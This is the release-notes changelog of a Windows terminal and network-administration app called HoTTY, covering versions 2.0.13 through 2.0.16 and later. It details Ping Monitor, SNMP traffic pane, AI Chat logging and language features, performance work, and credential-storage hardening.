- **Ping Monitor logs open as a table.** `.csv` files now appear in the Log Viewer's file list — until now they were written but never listed — and open as a table with a header row rather than as comma-separated text. Search runs over the cells, so a highlight can never straddle a comma that is really a column edge, and **Only matching lines** filters whole rows. Long files show their first 5,000 rows with a notice saying so, and a button in the search bar switches back to raw text.

### Improvements

- **The Ping Monitor pings every target at once.** A polling cycle used to work through the target list one host at a time, which made a cycle take as long as all of its targets added together: roughly 32 ms for a LAN address that answers immediately, but around 2.6 seconds for one that stays silent. With 50 targets and a handful unreachable, tens of seconds could pass before a single row updated. Every target in a cycle is now pinged at the same time — up to 100 at once — so a cycle takes about as long as its slowest single target instead of the sum of them all. The table's row order is unchanged.

### Bug Fixes

- **Ping Monitor CSV logging could silently write nothing.** HoTTY only writes logs into a folder you have approved through a native dialog; a path that merely arrives as text is deliberately not enough, so that no typed or imported path can quietly grant write access. The Ping Monitor's log folder, however, was a plain text box, which could never produce that approval — so ticking **CSV Logging** and typing a path produced no file and no explanation. The pane now uses the same logging folder as everything else, the one set in **Settings → General**, and shows you which folder that is. The checkbox is unavailable until that folder is set, and if the folder has not been approved the pane says so instead of leaving you hunting for a file that was never written. Monitoring itself still runs either way — only the CSV side is affected.

## v2.0.16

**The v2.0.16 stable release, consolidating the v2.0.16 beta series.** This release changes almost nothing about what HoTTY does — it is about how hard it works to do it. The app no longer loads everything it might eventually need in order to start, and the Windows program itself is now built as a single optimized unit, so it is smaller on disk and lighter in memory. Output arriving faster than it can be drawn — a large `cat`, a `display current-configuration` on a switch — is handed to the display in far fewer, larger pieces, and several parts of the interface that were doing a great deal of work on *every frame* of that output no longer do. Typing is deliberately untouched: nothing is ever held back waiting for more to arrive, so a keystroke still echoes exactly as immediately as before. Alongside that, stopping a Ping Monitor now really stops it, HoTTY's own debug log keeps enough history to be worth reading, and one cryptography library has left the shipped app.

### Improvements

- **A smaller, lighter app.** The code the app has to read and parse in order to start is down by roughly 60%, and its stylesheet by about three quarters, because the panes, dialogs and translations you have not opened are no longer part of it — they are read only if and when you use them, so a pane you never touch is never loaded at all. Alongside that, the program file is built as a single optimized unit rather than sixteen separate ones, which takes about 3.4 MB off it (a 13% reduction). The installer shrinks only slightly, as it already compresses the program on the way in. Startup is a little quicker as well, but only a little: most of the wait between launching HoTTY and seeing its window is the Windows web runtime starting up, and that part is unchanged. Everything still behaves exactly as before: the first frame is drawn in your language, not in English, and switching **Settings → General → Display language** is still immediate.
- **Debug logs now keep enough history to be worth reading.** HoTTY's own debug log rotated every 40 KB and kept only one previous file, so by the time you noticed a problem and went looking, the part that mattered had usually been thrown away. Each file now holds up to 512 KB and two are kept. The release build also stops writing a second copy of every line to a console output that does not exist in a windowed application. This is the log under `%APPDATA%\com.hotty.terminal\logs\`, reachable from **Settings → About** — your session logs are a separate thing and are unaffected.
- **The bundled Third-Party Licenses data is smaller.** The license manifest — over 800 packages — is no longer stored with the indentation that made it human-readable. Nothing ever displays that file as text, so the formatting only cost 47 KB of disk space and a little extra work each time **Settings → About → Third-Party Licenses** was opened.
- **Even button spacing in the GCP Instances pane header.** Its toolbar buttons sat slightly tighter together than the ones in every other pane header.

### Performance

- **Bulk output is delivered in far fewer, larger pieces.** When a device sends output faster than the display can absorb it, HoTTY now gathers everything that has *already* arrived and hands it over in one go, instead of once per read. Each hand-over carries a fixed cost that has nothing to do with how much text it contains, and a fast `cat` or a long `display current-configuration` was paying that cost hundreds of times over. Nothing is ever delayed to make this happen — only what is already waiting gets combined, so an interactive echo, which has nothing queued behind it, still goes straight through on its own. This applies equally to SSH, Telnet, Serial, WSL, local shells and GCP IAP sessions.
- **The prompt marker rail no longer redraws your entire scrollback.** With prompt highlighting on — the default — every detected prompt and output block anywhere in the scrollback had a marker rebuilt for it on every frame of arriving output. With the default 10,000-line scrollback and a long dump that marks almost every line, that meant rebuilding thousands of markers to show the forty or so that fit on screen. Only the markers actually in view are built now. Clicking one still selects the whole block, including the parts scrolled out of sight.
- **Prompt detection does far less work per line.** For each line that appeared, all eight prompt patterns were rebuilt from their text before being matched, and the line was normalized for accented and combining characters whether or not it contained any. The patterns are now prepared once, when you change them, and the normalization is skipped for ordinary text. Re-checking after the cursor moves is also limited to the lines that can actually have changed.
- **A discarded line of terminal output no longer costs a search of the whole window.** HoTTY keeps track of whether a dialog or menu is currently open. Anything at all leaving the page made it re-examine the entire window to find out — and during heavy output the terminal discards rows continuously, which turned that search into the second most expensive thing the interface was doing. It now inspects only what actually left, so terminal churn costs nothing.
- **The terminal scrollbar no longer forces the page to be re-measured mid-frame.** Keeping the custom scrollbar in step with the terminal read the scrollbar's position on every rendered frame. The terminal has just rewritten its rows at that moment, so the browser engine is obliged to recalculate the page layout there and then in order to answer, instead of at its own convenience. The scrollbar now tracks its own position and consults the page only when you move it yourself, where the answer is free — and it reuses an animation callback that is already pending instead of queueing a fresh one for every update during bulk output.
- **Changing one setting no longer redraws the whole interface.** The part of HoTTY that manages sessions was listening for changes to every setting, so altering any single one — a colour, a font size, a checkbox — triggered a redraw of the entire app. It now listens only to the three settings it actually reacts to.
- **Waiting for output no longer ties up the app's worker threads.** Local shells, WSL, Serial and GCP IAP sessions read from their device with a call that simply waits until something arrives. Each open session was holding one of the app's general-purpose worker threads for as long as it stayed open, so on a four-core machine four such sessions could leave very little free for everything else happening in the background. Those reads now run on a pool intended for exactly this kind of waiting.
- **Session logging costs nothing while it is switched off.** Every piece of terminal output from every session was queueing behind a single app-wide lock purely to discover that logging was not enabled — which is the default.
- **Less work on each piece of output that arrives.** The step that strips a line-wrap control sequence out of incoming text used to rebuild its search patterns and copy the whole text every time, whether or not the sequence was actually present. It now checks first, and in the ordinary case copies nothing at all.
- **Copy on select no longer writes to the clipboard mid-drag.** With **Copy on select** enabled, dragging across the terminal wrote to the Windows clipboard continuously as the selection grew. It now writes once the selection settles. What ends up on the clipboard is the final selection, exactly as before.

### Bug Fixes

- **Stopping a Ping Monitor did not stop it straight away.** Stopping a monitor, closing its pane, or restarting it with different targets only *asked* the background job to stop, and it checked for that request only between polling cycles. A cycle already under way therefore ran to the end first — up to five seconds for every target in the list — and still wrote that final round to the CSV log and pushed it to the interface after you had stopped it. Teardown now waits briefly for the job to wind down on its own and then forcibly ends it, so a monitor is always finished within about two seconds of asking.
- **`ping` processes could be left running in the background.** When a ping did not answer within its five-second limit, HoTTY gave up waiting but never terminated the underlying `ping` process, so unreachable targets slowly accumulated abandoned processes for as long as the monitor ran. Each ping is now terminated together with the attempt that started it, both on timeout and when the monitor shuts down.

### Security

- **One fewer cryptography library inside the app.** HoTTY compiled in two independent cryptographic implementations: the one the SSH stack uses, and a second one whose only purpose was signing the token for **Vertex AI** service-account sign-in. That signing now uses the same library as everything else, so the second implementation is gone from the shipped app — one less codebase carrying cryptographic code that has to be watched for security advisories. Vertex AI sign-in is unchanged.
- **The sanitizer that cleans AI Chat answers has been updated.** DOMPurify — which strips anything dangerous out of a formatted AI reply before it is displayed — is updated to a version that fixes a published cross-site-scripting advisory. HoTTY does not use the affected mode, so the flaw was not reachable from the app, but the fixed version ships from this release onwards.

## v2.0.16-beta3

**The graphics-card renderer added in beta2 is removed — measured side by side, it made no difference.** The beta2 notes claimed that drawing the terminal with the graphics card is faster. Tested against the workload it should have suited best — heavily coloured output, which is exactly what the previous method handles worst — it was no quicker, and the first screenful was actually slower while the graphics pipeline warmed up. So it is gone, along with the roughly 120 KB of code it added. What this release does contain is work found by profiling the app rather than reasoning about it: several parts of the interface were doing a great deal of work on every frame of incoming output, and no longer do. None of this changes what you see on screen — it is about how hard the app works to put it there, which shows up as steadier scrolling on a busy machine and less battery use on a laptop.

### Performance

- **The prompt marker rail no longer redraws your entire scrollback.** With prompt highlighting on — the default — every detected prompt and output block anywhere in the scrollback had a marker rebuilt for it on every frame of arriving output. With the default 10,000-line scrollback and a long dump that marks almost every line, that meant rebuilding thousands of markers to show the forty or so that fit on screen. Only the markers actually in view are built now. Clicking one still selects the whole block, including the parts scrolled out of sight.
- **Prompt detection does far less work per line.** For each line that appeared, all eight prompt patterns were rebuilt from their text before being matched, and the line was normalized for accented and combining characters whether or not it contained any. The patterns are now prepared once, when you change them, and the normalization is skipped for ordinary text. Re-checking after the cursor moves is also limited to the lines that can actually have changed.
- **Changing one setting no longer redraws the whole interface.** The part of HoTTY that manages sessions was listening for changes to every setting, so altering any single one — a colour, a font size, a checkbox — triggered a redraw of the entire app. It now listens only to the three settings it actually reacts to.
- **The terminal scrollbar no longer forces the page to be re-measured mid-frame.** Keeping the custom scrollbar in step with the terminal read its position immediately after changing its size, which obliges the browser engine to recalculate the layout there and then instead of at its own convenience, and it queued a fresh animation callback for every such update during bulk output. It now reads before it writes, and reuses a callback that is already pending.

### Improvements

- **Debug logs now keep enough history to be worth reading.** HoTTY's own debug log rotated every 40 KB and kept only one previous file, so by the time you noticed a problem and went looking, the part that mattered had usually been thrown away. Each file now holds up to 512 KB and two are kept. The release build also stops writing a second copy of every line to a console output that does not exist in a windowed application. This is the log under `%APPDATA%\com.hotty.terminal\logs\`, reachable from **Settings → About** — your session logs are a separate thing and are unaffected.

## v2.0.16-beta2

**HoTTY now keeps up with output that arrives faster than it can draw it.** Dumping a large file, running `display current-configuration` on a switch, or scrolling back through a busy session used to make the app work far harder than the amount of text justified: every burst of output coming off the device was handed to the display separately no matter how small, and the terminal grid was then redrawn one HTML element at a time. Both of those are addressed here. Typing is deliberately untouched — nothing is ever held back waiting for more to arrive, so a keystroke still echoes exactly as immediately as it did before.

### Performance

- **Bulk output is delivered in far fewer, larger pieces.** When a device sends output faster than the display can absorb it, HoTTY now gathers everything that has *already* arrived and hands it over in one go, instead of once per read. Each hand-over carries a fixed cost that has nothing to do with how much text it contains, and a fast `cat` or a long `display current-configuration` was paying that cost hundreds of times over. Nothing is ever delayed to make this happen — only what is already waiting gets combined, so an interactive echo, which has nothing queued behind it, still goes straight through on its own. This applies equally to SSH, Telnet, Serial, WSL, local shells and GCP IAP sessions.
- **The terminal is now drawn by the graphics card.** The grid used to be assembled from HTML elements — one per run of same-styled text, per row, every frame — which is the slowest layer during heavy scrolling. HoTTY now draws the whole grid with WebGL instead. If your machine cannot provide it (remote desktop sessions, older graphics drivers) or it becomes unavailable while you are working, HoTTY quietly goes back to the previous method and carries on. There is nothing to configure and nothing to notice apart from the speed.
- **Waiting for output no longer ties up the app's worker threads.** Local shells, WSL, Serial and GCP IAP sessions read from their device with a call that simply waits until something arrives. Each open session was holding one of the app's general-purpose worker threads for as long as it stayed open, so on a four-core machine four such sessions could leave very little free for everything else happening in the background. Those reads now run on a pool intended for exactly this kind of waiting.
- **Session logging costs nothing while it is switched off.** Every piece of terminal output from every session was queueing behind a single app-wide lock purely to discover that logging was not enabled — which is the default.
- **Less work on each piece of output that arrives.** The step that strips a line-wrap control sequence out of incoming text used to rebuild its search patterns and copy the whole text every time, whether or not the sequence was actually present. It now checks first, and in the ordinary case copies nothing at all.
- **Copy on select no longer writes to the clipboard mid-drag.** With **Copy on select** enabled, dragging across the terminal wrote to the Windows clipboard continuously as the selection grew. It now writes once the selection settles. What ends up on the clipboard is the final selection, exactly as before.

### Security

- **The sanitizer that cleans AI Chat answers has been updated.** DOMPurify — which strips anything dangerous out of a formatted AI reply before it is displayed — is updated to a version that fixes a published cross-site-scripting advisory. HoTTY does not use the affected mode, so the flaw was not reachable from the app, but the fixed version ships from this release onwards.

## v2.0.16-beta1

**HoTTY is smaller and lighter, and stopping a Ping Monitor now actually stops it.** The app no longer loads everything it might eventually need in order to start: the seven non-English translation catalogs, the utility panes and the dialogs are each loaded the moment you first use them, so a feature you never open costs nothing to have. The Windows program itself is now built with whole-program optimization on top of that. Nothing about how the app works changes — this release is about the space HoTTY takes up in memory and on disk, and one background job that did not shut down cleanly.

### Improvements

- **A smaller, lighter app.** The code the app has to read and parse in order to start is down by roughly 60%, and its stylesheet by about three quarters, because the panes, dialogs and translations you have not opened are no longer part of it — they are read only if and when you use them, so a pane you never touch is never loaded at all. Alongside that, the program file is built as a single optimized unit rather than sixteen separate ones, which takes about 3.4 MB off it (a 13% reduction). The installer shrinks only slightly, as it already compresses the program on the way in. Startup is a little quicker as well, but only a little: most of the wait between launching HoTTY and seeing its window is the Windows web runtime starting up, and that part is unchanged. Everything still behaves exactly as before: the first frame is drawn in your language, not in English, and switching **Settings → General → Display language** is still immediate.
- **The bundled Third-Party Licenses data is smaller.** The license manifest — over 800 packages — is no longer stored with the indentation that made it human-readable. Nothing ever displays that file as text, so the formatting only cost 47 KB of disk space and a little extra work each time **Settings → About → Third-Party Licenses** was opened.
- **Even button spacing in the GCP Instances pane header.** Its toolbar buttons sat slightly tighter together than the ones in every other pane header.

### Bug Fixes

- **Stopping a Ping Monitor did not stop it straight away.** Stopping a monitor, closing its pane, or restarting it with different targets only *asked* the background job to stop, and it checked for that request only between polling cycles. A cycle already under way therefore ran to the end first — up to five seconds for every target in the list — and still wrote that final round to the CSV log and pushed it to the interface after you had stopped it. Teardown now waits briefly for the job to wind down on its own and then forcibly ends it, so a monitor is always finished within about two seconds of asking.
- **`ping` processes could be left running in the background.** When a ping did not answer within its five-second limit, HoTTY gave up waiting but never terminated the underlying `ping` process, so unreachable targets slowly accumulated abandoned processes for as long as the monitor ran. Each ping is now terminated together with the attempt that started it, both on timeout and when the monitor shuts down.

### Security

- **One fewer cryptography library inside the app.** HoTTY compiled in two independent cryptographic implementations: the one the SSH stack uses, and a second one whose only purpose was signing the token for **Vertex AI** service-account sign-in. That signing now uses the same library as everything else, so the second implementation is gone from the shipped app — one less codebase carrying cryptographic code that has to be watched for security advisories. Vertex AI sign-in is unchanged.

## v2.0.15

**The AI now answers in the language your app is set to, and the language picker finally works mid-conversation.** Set HoTTY to 日本語 and the AI replies in Japanese without you configuring anything else — the AI Chat language selector defaults to **Auto**, which follows **Settings → General → Display language**. Changing the language during a conversation now actually switches it, which it did not before. Also in this release: terminals no longer get stuck at 80 columns on devices that latch the width at connect, such as Huawei USG/VRP.

### New Features

- **The AI answers in your app's language by default.** The AI Chat language selector has a new **Auto** setting, and it is the default: the AI replies in whatever language the interface is set to, so switching **Settings → General → Display language** switches the AI too. The option is labelled with the language it currently resolves to — *Auto (日本語)* — so it is never a guess. Pin a specific language from the same selector at any time; the list is unchanged.

### Improvements

- **One answer language for the whole app.** The AI answer language used to be remembered per AI Chat pane in browser storage. It now lives in your settings alongside everything else, which means every conversation in every window shares it, and a change reaches conversations that are already under way rather than only new ones. Your existing choice is carried over automatically the first time you start this version.
- **The new tab appears the moment you press Connect.** It sits behind the connect dialog showing its connecting state, instead of appearing only once the connection succeeds. Cancelling or a failed attempt still leaves no tab behind, and the dialog stays open and editable exactly as before.
- **Clearer wording for the display-language setting.** Both **Settings → General** and **Help** now say that the AI response language follows the interface by default and where to override it.

### Bug Fixes

- **Changing the AI answer language mid-conversation did nothing.** Picking a different language only affected new conversations — an ongoing one carried on in the old language however many times you switched. Two things caused it: selecting **English** sent no language instruction at all, and because the whole conversation is replayed to the model on every turn, the earlier replies simply decided the language. Every request now carries an explicit language instruction that overrides the earlier turns, and the moment you switch, each open conversation is told so at its very next message. Commands inside execute blocks, terminal output, file paths and identifiers are explicitly exempt, so nothing that gets run on a device is ever translated.
- **Ask AI ignored your language and reset your persona.** Right-clicking a terminal selection and asking a question read the answer language from the old per-pane storage — where English produced no instruction — and overwrote the chat's system prompt in the process, silently dropping the persona you had selected. Both paths now share a single language resolver, and Ask AI no longer touches the system prompt of a chat pane that is already open.
- **Terminals stuck at 80 columns on width-latching devices.** On hardware that fixes the terminal width at login and ignores later resizes (Huawei USG/VRP and similar), sessions could come up at 80 columns and stay there — letterboxed inside a much wider pane — undoing what **Fixed terminal size** is for. The terminal was not being created until the connection had already succeeded, so it never got the chance to report its real width before the remote side was asked for a size, and an 80x24 fallback was used. The terminal is now created and measuring while the connection is still being made, and it retries that first measurement until the renderer can give a real figure, so the true width is reported in time.

### Security

- **One less permission in the shipped app.** HoTTY no longer requests permission to open a native *Save* file dialog. Nothing in the interface has used it since the Text Editor and File Explorer panes were removed in v2.0.14, so it is gone from the app's capability set entirely.

## v2.0.14

**The v2.0.14 stable release, consolidating the v2.0.14 beta series.** The headline changes: a new **Interface Traffic** pane watches live SNMP counters on your switches and routers, so throughput sits next to the terminals you are working in; **AI Chat conversations are now saved to disk** as Markdown in the same folder as your session logs; the **Log Viewer gained a proper search box** with `Ctrl+F`, regular expressions and jump-to-match; and the rarely used **Text Editor and File Explorer panes were removed**, alongside a substantial hardening pass on the Windows DPAPI layer that protects your saved credentials.

### Removed

- **Text Editor and File Explorer panes.** Both are removed completely — from the tab bar's feature menu, from **Settings → Features**, and from Help. Five utility panes remain: **Log Viewer**, **Ping Monitor**, **AI Chat**, **File Server**, and **Web Browser**. If you had either one enabled, the leftover setting is tidied up automatically the first time you start this version — nothing to do on your side. Roughly 3,000 lines of code and one npm dependency went with them, so both the installer and the running app are a little lighter.

### New Features

- **Interface Traffic pane (SNMP).** A new utility pane that polls a network device's interface table and shows live per-interface throughput. **List interfaces** tests the connection and discovers what the device has; **Start** then begins polling and fills in **In/Out bps**, **In/Out pps**, **errors** and **discards** alongside each interface's name, description, status and speed. Rates appear from the second poll onward — the first one establishes the baseline. Sort by any column, filter by name or description, and tick **Up only** to hide interfaces that are down. Enable it under **Settings → Features**; it is on by default.
- **SNMP v2c and v3.** v2c takes a community string; v3 supports all three security levels — **noAuthNoPriv**, **authNoPriv** and **authPriv** — with MD5/SHA authentication and DES/AES privacy, plus an optional context name. The pane warns you inline when noAuthNoPriv is selected, since that sends everything unauthenticated and in the clear.
- **64-bit counters, with a warning when the device has none.** Where the device offers `ifXTable`, HoTTY reads the 64-bit counters. Older agents that only expose the 32-bit ones still work, but the pane shows a **32-bit counters** badge explaining that those wrap in roughly 34 seconds on a saturated 1 Gbps link.
- **Search in the Log Viewer.** `Ctrl+F` opens a search box over the open log file. Move between hits with `Enter` and `Shift+Enter`, watch a live match count, and switch on **Match case**, **Use regular expression**, or **Matching lines only** to collapse the view down to just the lines that hit. An invalid regular expression is reported inline instead of silently finding nothing.
- **AI chat transcripts saved as Markdown.** While logging is on, each conversation is appended live to `YYYYMMDDHHMMSS-AICHAT-(Chat).md` in your log folder. The file opens with the model, AI provider, and the terminals the tab was watching, then records every turn with a timestamp. Your messages are written inside a code block so pasted terminal output can't mangle the formatting; the AI's replies stay as plain Markdown, so headings, lists, and code blocks read exactly as they do in the pane. Each turn lands on disk the moment it appears, so nothing is lost if the app is closed or killed mid-conversation.
- **AI chat logs in the Log Viewer.** The Log Viewer now lists `.md` files alongside `.txt` and `.log` ones, sorted together by time, so a chat and the session it was about sit side by side. Type `AICHAT` in the filter box to see just the conversations.
- **A new file per conversation.** Starting a new chat, closing a tab, or switching AI provider closes the current transcript and begins a fresh one on the next message — the same way reconnecting a terminal starts a new session log. The filename records the tab's name at the moment the file is created.

### Improvements

- **Poll interval adjustable without reconnecting.** Changing the interval retunes a running watcher in place, so you can go coarser or finer without dropping the SNMP session and losing your rate baseline.
- **Interface Traffic polls once a minute by default.** A MIB walk is cheap for HoTTY but not for the device's control plane, and traffic trends read fine at one-minute granularity. Pick a shorter interval per pane when you are actively watching a link.
- **Connection settings remembered per pane.** Each Interface Traffic pane keeps its own device settings. Tick **Remember these connection settings** to keep the credentials too; leave it off and they are asked for each time.
- **Live watcher status.** The pane reports whether it is running or stopped, the current interval, the actual poll time in milliseconds, the device's uptime, and a **Stale** indicator when replies stop arriving.
- **Clearer log folder help text.** The hint under **Log Folder Path** now describes both file types you will find there.
- **New help section for AI chat logs.** **Help → Session Logging & Log Viewer** explains where transcripts go, what starts a new file, and that attached images are noted but not saved.
- **Snappier pane highlight.** The flash that marks the newly focused pane when you move with `Ctrl+Tab` is now half as long.
- **Disabled AI Chat buttons stop looking clickable.** Header buttons that are currently unavailable no longer light up on hover.

### Bug Fixes

- **The built-in themes ship complete again.** The Dark, Light and Medium theme files bundled with the app had not been refreshed since v2.0.0-beta1, so the copies that actually shipped were missing 18 colours that newer parts of the interface expect, and carried an outdated Dark accent colour. In practice the **connecting** tab and pane, the terminal letterbox, and the tab danger gradient kept the colours of whichever theme happened to load first and did not follow a theme switch. All three built-in themes are current again, and the two copies are now checked against each other so they cannot drift apart unnoticed.

### Security

- **SNMP credentials are encrypted with Windows DPAPI.** Community strings and v3 authentication and privacy passwords are encrypted before being stored, and only when you asked for them to be remembered. They are also registered with the log redaction filter, so they cannot surface in a debug log.
- **Saved credentials can no longer be used to decrypt another application's secrets.** HoTTY encrypts credentials with Windows DPAPI plus an app-specific binding, so a blob produced by some other program cannot be opened through HoTTY. Until now the decrypt path quietly retried *without* that binding whenever the first attempt failed, which undid the guarantee it was there to provide. That retry is gone from the path the app uses; it survives only where HoTTY reads back its own files.
- **Credentials written by pre-2.0 builds are upgraded in place.** Anything still in the older format is re-encrypted with the current binding the first time your host tree loads — including **SSH key passphrases**, which the previous migration silently skipped. The plaintext never leaves the process.
- **One unreadable credential no longer blanks the rest.** Decrypting the host tree used to be all-or-nothing: a single damaged entry emptied every other username and password in the list. A failure is now contained to the one field, which is left empty so you know to re-enter it.
- **A saved credential can never be silently replaced with a blank.** A failed decryption could previously be written back over the real value during the host tree's automatic upgrade pass, destroying it for good. The original encrypted value is now always kept.
- **The log folder can no longer be a network path.** A UNC path such as `\\server\share` is rejected before anything touches the disk, so Windows can never be steered into authenticating against a remote share while logging is being set up.
- **AI chat transcripts obey the same folder approval as session logs.** A transcript can only be written to a folder you approved through the native picker or confirm dialog; the check runs before anything touches the disk, and an unapproved path creates no file or directory. Chat tab names are sanitized before use in a filename, so a name can never steer the file out of the approved folder.
- **Image attachments are recorded, not stored.** Only the image type and size are written to the transcript — the image data itself never leaves the app, which also keeps transcripts small enough for the Log Viewer to open.
- **Logging failures are surfaced, never silent.** If a write fails, HoTTY tells you once and stops logging that conversation instead of quietly saving an incomplete transcript. Changing the log folder re-enables it.
- **What you type is saved exactly as typed.** Terminal output that HoTTY sends to the AI is redacted first, but text you write yourself is not — so avoid typing credentials into the chat. The help text now says so.

## v2.0.14-beta3

**A new Interface Traffic pane watches live SNMP counters on your network gear, and the Log Viewer finally has a proper search box.** Point the pane at a switch or router over SNMP v2c or v3 and it lists every interface, then refreshes bps, pps, errors and discards on each poll — no separate monitoring tool to open alongside your terminals. In the Log Viewer, `Ctrl+F` now opens an in-pane search with regular expressions, case matching, and jump-to-match navigation.

### New Features

- **Interface Traffic pane (SNMP).** A new utility pane that polls a network device's interface table and shows live per-interface throughput. **List interfaces** tests the connection and discovers what the device has; **Start** then begins polling and fills in **In/Out bps**, **In/Out pps**, **errors** and **discards** alongside each interface's name, description, status and speed. Rates appear from the second poll onward — the first one establishes the baseline. Sort by any column, filter by name or description, and tick **Up only** to hide interfaces that are down. Enable it under **Settings → Features**; it is on by default.
- **SNMP v2c and v3.** v2c takes a community string; v3 supports all three security levels — **noAuthNoPriv**, **authNoPriv** and **authPriv** — with MD5/SHA authentication and DES/AES privacy, plus an optional context name. The pane warns you inline when noAuthNoPriv is selected, since that sends everything unauthenticated and in the clear.
- **64-bit counters, with a warning when the device has none.** Where the device offers `ifXTable`, HoTTY reads the 64-bit counters. Older agents that only expose the 32-bit ones still work, but the pane shows a **32-bit counters** badge explaining that those wrap in roughly 34 seconds on a saturated 1 Gbps link.
- **Search in the Log Viewer.** `Ctrl+F` opens a search box over the open log file. Move between hits with `Enter` and `Shift+Enter`, watch a live match count, and switch on **Match case**, **Use regular expression**, or **Matching lines only** to collapse the view down to just the lines that hit. An invalid regular expression is reported inline instead of silently finding nothing.

### Improvements

- **Poll interval adjustable without reconnecting.** Changing the interval retunes a running watcher in place, so you can go coarser or finer without dropping the SNMP session and losing your rate baseline.
- **Connection settings remembered per pane.** Each Interface Traffic pane keeps its own device settings. Tick **Remember these connection settings** to keep the credentials too; leave it off and they are asked for each time.
- **Live watcher status.** The pane reports whether it is running or stopped, the current interval, the actual poll time in milliseconds, the device's uptime, and a **Stale** indicator when replies stop arriving.
- **`tauri dev` no longer reloads the app on every Rust rebuild.** Vite was watching `src-tauri/target/`, which cargo rewrites constantly, so each backend rebuild triggered a full page reload that wiped every open feature pane. Development-only — the shipped app is unaffected.
- **Shared timestamp formatting.** The civil-date math the Ping Monitor carried privately moved into one place that both it and the new pane use, removing a duplicated copy rather than adding a third.

### Security

- **SNMP credentials are encrypted with Windows DPAPI.** Community strings and v3 authentication and privacy passwords are encrypted before being stored, and only when you asked for them to be remembered. They are also registered with the log redaction filter, so they cannot surface in a debug log.

## v2.0.14-beta2

**Text Editor and File Explorer are gone, and the encryption behind your saved credentials got a substantial hardening pass.** Those two panes were used so rarely that they never received the attention the others did, so removing them leaves five focused utility panes and a smaller, lighter app. Alongside that, the Windows DPAPI layer that protects your saved usernames, passwords and key passphrases no longer accepts anything it did not encrypt itself.

### Removed

- **Text Editor and File Explorer panes.** Both are removed completely — from the tab bar's feature menu, from **Settings → Features**, and from Help. Five utility panes remain: **Log Viewer**, **Ping Monitor**, **AI Chat**, **File Server**, and **Web Browser**. If you had either one enabled, the leftover setting is tidied up automatically the first time you start this version — nothing to do on your side. Roughly 3,000 lines of code and one npm dependency went with them, so both the installer and the running app are a little lighter.

### Security

- **Saved credentials can no longer be used to decrypt another application's secrets.** HoTTY encrypts credentials with Windows DPAPI plus an app-specific binding, so a blob produced by some other program cannot be opened through HoTTY. Until now the decrypt path quietly retried *without* that binding whenever the first attempt failed, which undid the guarantee it was there to provide. That retry is gone from the path the app uses; it survives only where HoTTY reads back its own files.
- **Credentials written by pre-2.0 builds are upgraded in place.** Anything still in the older format is re-encrypted with the current binding the first time your host tree loads — including **SSH key passphrases**, which the previous migration silently skipped. The plaintext never leaves the process.
- **One unreadable credential no longer blanks the rest.** Decrypting the host tree used to be all-or-nothing: a single damaged entry emptied every other username and password in the list. A failure is now contained to the one field, which is left empty so you know to re-enter it.
- **A saved credential can never be silently replaced with a blank.** A failed decryption could previously be written back over the real value during the host tree's automatic upgrade pass, destroying it for good. The original encrypted value is now always kept.
- **The log folder can no longer be a network path.** A UNC path such as `\\server\share` is rejected before anything touches the disk, so Windows can never be steered into authenticating against a remote share while logging is being set up.

### Improvements

- **Snappier pane highlight.** The flash that marks the newly focused pane when you move with `Ctrl+Tab` is now half as long.
- **Disabled AI Chat buttons stop looking clickable.** Header buttons that are currently unavailable no longer light up on hover.

## v2.0.14-beta1

**AI Chat conversations are now saved to disk, the same way terminal sessions already were.** Turn on **Settings → General → Logging** and every AI Chat conversation is written to a Markdown file in the same folder as your session logs — and shows up in the Log Viewer right next to them. Nothing else to configure: same checkbox, same folder, same folder-approval prompt.

### New Features

- **AI chat transcripts saved as Markdown.** While logging is on, each conversation is appended live to `YYYYMMDDHHMMSS-AICHAT-(Chat).md` in your log folder. The file opens with the model, AI provider, and the terminals the tab was watching, then records every turn with a timestamp. Your messages are written inside a code block so pasted terminal output can't mangle the formatting; the AI's replies stay as plain Markdown, so headings, lists, and code blocks read exactly as they do in the pane. Each turn lands on disk the moment it appears, so nothing is lost if the app is closed or killed mid-conversation.
- **AI chat logs in the Log Viewer.** The Log Viewer now lists `.md` files alongside `.txt` and `.log` ones, sorted together by time, so a chat and the session it was about sit side by side. Type `AICHAT` in the filter box to see just the conversations.
- **A new file per conversation.** Starting a new chat, closing a tab, or switching AI provider closes the current transcript and begins a fresh one on the next message — the same way reconnecting a terminal starts a new session log. The filename records the tab's name at the moment the file is created.

### Improvements

- **Clearer log folder help text.** The hint under **Log Folder Path** now describes both file types you will find there.
- **New help section for AI chat logs.** **Help → Session Logging & Log Viewer** explains where transcripts go, what starts a new file, and that attached images are noted but not saved.

### Security

- **AI chat transcripts obey the same folder approval as session logs.** A transcript can only be written to a folder you approved through the native picker or confirm dialog; the check runs before anything touches the disk, and an unapproved path creates no file or directory. Chat tab names are sanitized before use in a filename, so a name can never steer the file out of the approved folder.
- **Image attachments are recorded, not stored.** Only the image type and size are written to the transcript — the image data itself never leaves the app, which also keeps transcripts small enough for the Log Viewer to open.
- **Logging failures are surfaced, never silent.** If a write fails, HoTTY tells you once and stops logging that conversation instead of quietly saving an incomplete transcript. Changing the log folder re-enables it.
- **What you type is saved exactly as typed.** Terminal output that HoTTY sends to the AI is redacted first, but text you write yourself is not — so avoid typing credentials into the chat. The help text now says so.

## v2.0.13

**Google Cloud IAP connections work end-to-end again, the New Connection dialog now waits with you instead of dropping you into an empty pane, and AI Chat's command verdicts got a quieter, expandable design.** IAP logins had been failing with `Permission denied (publickey)` since v2.0.3-beta4 — HoTTY now asks gcloud which account and key to use, enrolls your SSH key automatically on a fresh PC, and handles corporate Windows logins that are all digits. IAP sessions also verify the VM's host key now, instead of skipping the check entirely.

### New Features

- **Optional SSH user for GCP.** The GCP tab has a new **SSH user** box. Leave it blank — the normal case — and HoTTY detects the account automatically; fill it in for a VM that accepts a different one. A username saved on an IAP host entry takes priority over it.
- **One-click gcloud re-login in the GCP tab.** Whether your credentials expired or you were never signed in, the GCP tab now shows a **Run gcloud auth login** button that launches the Google sign-in in your browser — no need to open a terminal yourself. Finish signing in, then click ↻ to load your projects.

### Improvements

- **In-dialog connection progress.** Connecting from the New Session dialog now keeps the dialog open with a "Connecting…" indicator and a **Cancel** button, and the terminal pane appears only once the session actually connects — so a failed or cancelled attempt never leaves a dead tab in the grid. If it fails, the plain-English reason (authentication failed, host not found, …) is shown inline and your form is preserved so you can adjust and retry immediately. **Esc** or **✕** cancels an attempt in progress.
- **Live step-by-step progress for GCP/IAP.** The IAP pre-flight can take 30–45 seconds — resolving your SSH account, registering the key the first time, starting the tunnel, then authenticating. The dialog now shows which step it is on, on every tab (Hosts / GCP / Web), instead of a single spinner that looked frozen.
